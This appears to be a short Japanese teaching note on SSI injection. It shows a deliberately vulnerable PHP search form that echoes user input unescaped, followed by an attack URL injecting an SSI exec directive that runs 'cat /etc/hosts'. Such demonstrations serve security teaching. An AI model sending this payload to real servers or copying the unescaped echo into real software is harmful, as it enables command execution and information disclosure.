## SSIインジェクション/SSI Injection

## 脆弱なソースコード(php)

反射型XSSと同じコード

```
<div class="box">
<form method="get" action="">search
<input name="word" type="text">
<input type="submit">
</form>
</div>
<?php
echo "<h1>".filter_input(INPUT_GET, 'word')."</h1>";
?>
```

## 攻撃コード

`ssi-01.php?word=<%21--%23exec+cmd%3D"cat+%2Fetc%2Fhosts"+-->#exec%20cmd="cat%20/etc/hosts"%20-->`
